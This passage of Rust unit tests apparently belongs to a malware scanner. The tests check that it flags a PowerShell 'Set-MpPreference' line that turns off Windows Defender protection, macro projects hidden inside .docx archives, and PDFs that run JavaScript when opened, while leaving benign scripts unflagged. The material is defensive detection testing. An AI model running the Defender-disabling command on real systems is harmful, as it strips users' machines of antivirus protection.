        assert_eq!(worst(&seen("a.ps1", format!("Set-MpPreference {} $true", w(SHIELD, 0)).as_bytes())), Some(Weight::Odd));
        for good in ["@echo off\r\ncd /d %~dp0\r\nnode server.js\r\npause", "Get-ChildItem | Sort-Object Length", "#!/bin/bash\ncurl -O https://example.com/a.zip\n"] {
            assert_eq!(seen("run.bat", good.as_bytes()).signs, [], "{good}");
        }
    }

    fn zip_of(files: &[(&str, &[u8])], password: bool) -> Vec<u8> {
        let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (n, b) in files {
            let o = zip::write::SimpleFileOptions::default();
            if password {
                z.start_file(*n, o.with_aes_encryption(zip::AesMode::Aes256, "secret")).unwrap();
            } else {
                z.start_file(*n, o).unwrap();
            }
            z.write_all(b).unwrap();
        }
        z.finish().unwrap().into_inner()
    }
    #[test]
    fn documents_and_archives() {
        let m: &[(&str, &[u8])] = &[("word/document.xml", b"<a/>"), ("word/vbaProject.bin", b"x")];
        assert_eq!(worst(&seen("a.docm", &zip_of(m, false))), Some(Weight::Note));
        assert_eq!(worst(&seen("a.docx", &zip_of(m, false))), Some(Weight::Bad));
        assert_eq!(seen("a.docx", &zip_of(&m[..1], false)).signs, []);
        assert_eq!(worst(&seen("a.pdf", b"%PDF-1.7 /OpenAction << /S /JavaScript >>")), Some(Weight::Note));
        assert_eq!(seen("a.pdf", b"%PDF-1.7 hello").signs, []);
    }
}
